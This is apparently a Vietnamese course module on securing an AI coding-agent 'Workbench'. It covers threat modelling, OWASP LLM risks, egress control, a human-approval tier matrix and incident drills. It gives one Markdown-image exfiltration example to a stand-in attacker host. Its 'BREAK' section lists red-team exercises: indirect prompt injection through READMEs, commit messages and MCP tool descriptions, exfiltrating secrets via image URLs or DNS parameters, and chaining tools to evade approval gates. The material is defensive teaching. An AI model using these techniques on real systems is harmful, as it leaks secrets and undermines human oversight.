<!-- Sinh từ CURRICULUM.md bằng tools/build_repo.py. Sửa nội dung ở CURRICULUM.md -->

# M08 — AI Security, Safety & Governance

**Tuần 19–20 · Đầu vào:** M05, M06, M07 · **Workbench:** `v0.6`

## Mục tiêu
Cứng hóa (harden) toàn diện Workbench dựa trên mô hình hóa mối đe dọa bài bản: phá vỡ các tổ hợp quyền nguy hiểm, kiểm soát chặt đường ra mạng (network egress), tự động hóa bộ kiểm thử tấn công (red-team suite) trong CI và sẵn sàng quy trình ứng cứu thu hồi quyền khẩn cấp.

## Kiến thức cốt lõi

### M08.1. Mô hình hóa Mối đe dọa (Threat Modeling cho Hệ thống AI)
- `[A]` Xác định tài sản cần bảo vệ (secrets, mã nguồn độc quyền, dữ liệu khách hàng, tính toàn vẹn của thiết bị đích, ngân sách API), ranh giới tin cậy (trust boundaries) và bề mặt tấn công.
- `[A]` Áp dụng khung **STRIDE** kết hợp phân tích chuỗi lạm dụng công cụ (tool-chaining abuse cases) và xếp hạng rủi ro theo `Khả năng xảy ra × Mức độ thiệt hại`.

### M08.2. Các Mối đe dọa Đặc thù của LLM & Tổ hợp Nguy hiểm ("Lethal Trifecta")
Đối chiếu thực tế với **OWASP Top 10 for LLM Applications**:
- `[A]` **Direct & Indirect Prompt Injection:** chỉ thị độc hại nhúng trong tài liệu PDF, trang web, GitHub issue, commit message, code comment, log lỗi hoặc kết quả trả về từ tool/MCP bên thứ ba.
- `[A]` Rò rỉ thông tin nhạy cảm, trích xuất system prompt/dữ liệu của tenant khác.
- `[A]` **Xử lý đầu ra không an toàn (Insecure Output Handling):** thất thoát dữ liệu ngầm qua cú pháp ảnh/liên kết Markdown (`![img](https://attacker.tld/leak?d=...)`), XSS khi render giao diện web, hoặc SQL/command injection ở tầng hạ nguồn.
- `[A]` Trao quyền quá mức (Excessive Agency) và rủi ro chuỗi cung ứng (model weights không rõ nguồn, gói phụ thuộc, MCP server bên thứ ba cập nhật mã độc).
- `[A]` **Nguyên lý cắt Tổ hợp Nguy hiểm ("Lethal Trifecta"):** Một agent không bao giờ được phép đồng thời sở hữu cả ba yếu tố trong cùng một phiên không có rào chắn tất định:
  1. *Quyền đọc dữ liệu nhạy cảm/riêng tư*,
  2. *Tiếp xúc với nội dung bên ngoài không tin cậy*, và
  3. *Kênh truyền thông tin ra bên ngoài (mạng Internet mở, gửi email/webhook, render ảnh ngoài, push public repo)*.

### M08.3. Các Lớp Kiểm soát Bảo mật Kỹ thuật (Defense-in-Depth)
- `[A]` Cô lập môi trường chạy công cụ bằng container không đặc quyền (rootless container, read-only root filesystem, giới hạn CPU/RAM/PIDs).
- `[A]` **Kiểm soát đường ra mạng (Network Egress Allowlist):** chặn toàn bộ kết nối mạng mặc định từ sandbox/agent runner, chỉ mở đúng danh sách domain/IP cần thiết qua egress proxy hoặc firewall rule.
- `[A]` Làm sạch đầu ra trên giao diện (CSP chặt chẽ, vô hiệu hóa tự động tải ảnh/link ngoài từ câu trả lời của LLM).
- `[A]` Phát hiện bất thường về tần suất gọi tool/token (abuse & runaway cost breaker) và nhật ký audit chống sửa xóa.

### M08.4. Ma trận Phân lớp Hành động và Phê duyệt của Con người

| Lớp hành động | Ví dụ điển hình | Chính sách kiểm soát bắt buộc |
|---|---|---|
| **Lớp 0 — Read** | Đọc file trong phạm vi, tra cứu tài liệu được phân quyền | Tự động thực thi theo RBAC/ACL, ghi log truy cập |
| **Lớp 1 — Draft / Simulate** | Sinh bản đề xuất patch, sinh cấu hình mạng nháp, chạy mô phỏng | Tự động thực thi trong vùng nháp, chưa tác động hệ thống thật |
| **Lớp 2 — Reversible Isolated Write** | Ghi file và chạy test trong Git worktree/sandbox cô lập | Theo policy của task + khóa cứng phạm vi đường dẫn (Scope Lock) |
| **Lớp 3 — High-impact / External / Irreversible** | `git push`, deploy, áp cấu hình mạng, xóa dữ liệu, gửi request ra hệ thống ngoài | **Phê duyệt tường minh từng lần của con người** (gắn mã diff/payload cụ thể vào token duyệt) |
| **Lớp 4 — Safety-critical Physical Action** | Phát lệnh điều khiển cơ cấu chấp hành robot, biến tần, rơ-le, thiết bị y tế/ô tô | **Tuyệt đối không giao quyền quyết định an toàn cuối cùng cho LLM**; bắt buộc đi qua bộ giám sát/điều khiển an toàn tất định và phê duyệt vận hành |

### M08.5. Quản trị (Governance) và Chuẩn An toàn Chức năng
- `[A]` Phân loại dữ liệu, chính sách lưu giữ/xóa bỏ, thẩm định điều khoản zero-data-retention của nhà cung cấp model, quy trình ứng cứu sự cố (incident response) và truy quy trách nhiệm con người (human accountability).
- `[K]` Đối chiếu khung quản trị: **NIST AI Risk Management Framework (AI RMF)**, **ISO/IEC 42001**, cùng các quy định pháp luật hiện hành về bảo vệ dữ liệu cá nhân tại nơi triển khai.
- `[K]` Đối với hệ thống cơ điện tử / công nghiệp: định vị đúng kiến trúc theo các chuẩn an toàn chức năng (**IEC 61508**, **ISO 13849** cho máy móc công nghiệp, **ISO 26262** cho ô tô) — thành phần AI/LLM luôn được xếp ở vùng không tin cậy (untrusted advisory channel) nằm ngoài mạch an toàn (safety function) và không bao giờ thay thế safety case.

## Lab — Security Hardening & Incident Readiness (Workbench v0.6)
- Lập tài liệu **Threat Model** đầy đủ cho Workbench (`docs/security_threat_model.md`) kèm sơ đồ Data Flow Diagram có đánh dấu toàn bộ trust boundaries.
- Thiết lập **Network Egress Control** thực tế trên môi trường container của tool/agent runner (chặn mọi kết nối ra ngoài trừ endpoint được khai báo tường minh).
- Hoàn thiện cổng phê duyệt theo 5 lớp của Bảng M08.4 (token phê duyệt gắn chặt với mã băm `SHA-256` của payload/diff — nếu nội dung thay đổi dù 1 ký tự sau khi duyệt thì token lập tức vô hiệu).
- Xây dựng **Red-team Suite (≥ 30 kịch bản tấn công đa dạng)** tích hợp vào `evals/` để chạy trong CI Tier 2 (nhóm high-severity) và Tier 3 (toàn bộ).
- Viết **Incident Runbook** và tổ chức một buổi diễn tập bấm giờ thực tế: phát hiện dấu hiệu agent bị chiếm quyền điều khiển → cô lập mạng → thu hồi/xoay vòng credentials & kill phiên → kiểm tra audit log xác định phạm vi ảnh hưởng.

## BREAK
- Nhúng indirect prompt injection vào 5 kênh khác nhau: `README.md`, nội dung một commit message cũ, comment trong file header `.h`, thông báo lỗi giả từ một unit test, và phần mô tả tool của một mock MCP server độc hại.
- Tìm cách tuồn nội dung một biến môi trường hoặc file cấu hình nội bộ ra ngoài qua: (a) URL hình ảnh Markdown, (b) tham số truy vấn DNS/HTTP của một tool hợp lệ, và (c) chèn ngầm vào phần ghi chú báo cáo.
- Thử xâu chuỗi 3 tool hợp lệ ở Lớp 0–2 để đạt được hiệu ứng tương đương Lớp 3 mà không kích hoạt cổng phê duyệt (privilege escalation via tool chaining), hoặc đổi nhẹ nội dung patch sau khi đã nhận mã phê duyệt.

## Mạch E / S
- **E:** Bộ Red-team Suite trở thành thành phần cố định của Eval Harness M07, báo cáo tỷ lệ chặn tách theo mức độ nghiêm trọng (`Critical / High / Medium`).
- **S:** Module hợp nhất toàn diện mạch S trên toàn hệ thống.

## Quality Gate
- [ ] Tài liệu Threat Model xác định rõ tài sản, sơ đồ ranh giới tin cậy, tối thiểu **15 mối đe dọa cụ thể**, mỗi mối đe dọa đều ánh xạ tới biện pháp kiểm soát đã cài đặt và test kiểm chứng tương ứng.
- [ ] Red-team Suite ≥ 30 kịch bản chạy tự động trong CI; đạt **100% tỷ lệ chặn trên toàn bộ ca mức `Critical/High`** (rò rỉ secret, thoát sandbox, vượt cổng phê duyệt, thất thoát dữ liệu qua mạng).
- [ ] Có integration test chứng minh tiến trình bên trong agent/tool container **bị chặn hoàn toàn** khi cố kết nối tới một domain/IP nằm ngoài egress allowlist.
- [ ] Kiểm chứng bằng test rằng việc sửa đổi dù 1 byte trong diff/tham số sau khi cấp phép sẽ làm mã `approval_id` bị từ chối.
- [ ] Biên bản diễn tập ứng cứu sự cố thực tế chứng minh thời gian từ lúc phát cảnh báo đến khi thu hồi xong toàn bộ quyền/khóa và cô lập hoàn toàn hệ thống đạt **≤ 15 phút**.
- [ ] Toàn bộ Gate M00–M07 vẫn đạt.

## Tài liệu tham khảo
- OWASP — *Top 10 for Large Language Model Applications* & *Agentic AI Threats and Mitigations*.
- NIST — *Artificial Intelligence Risk Management Framework (AI RMF 1.0 & Generative AI Profile)*.
- MITRE ATLAS (Adversarial Threat Landscape for Artificial-Intelligence Systems).
- Simon Willison — Loạt bài phân tích về *Prompt Injection* và *The Lethal Trifecta for AI Agents*.

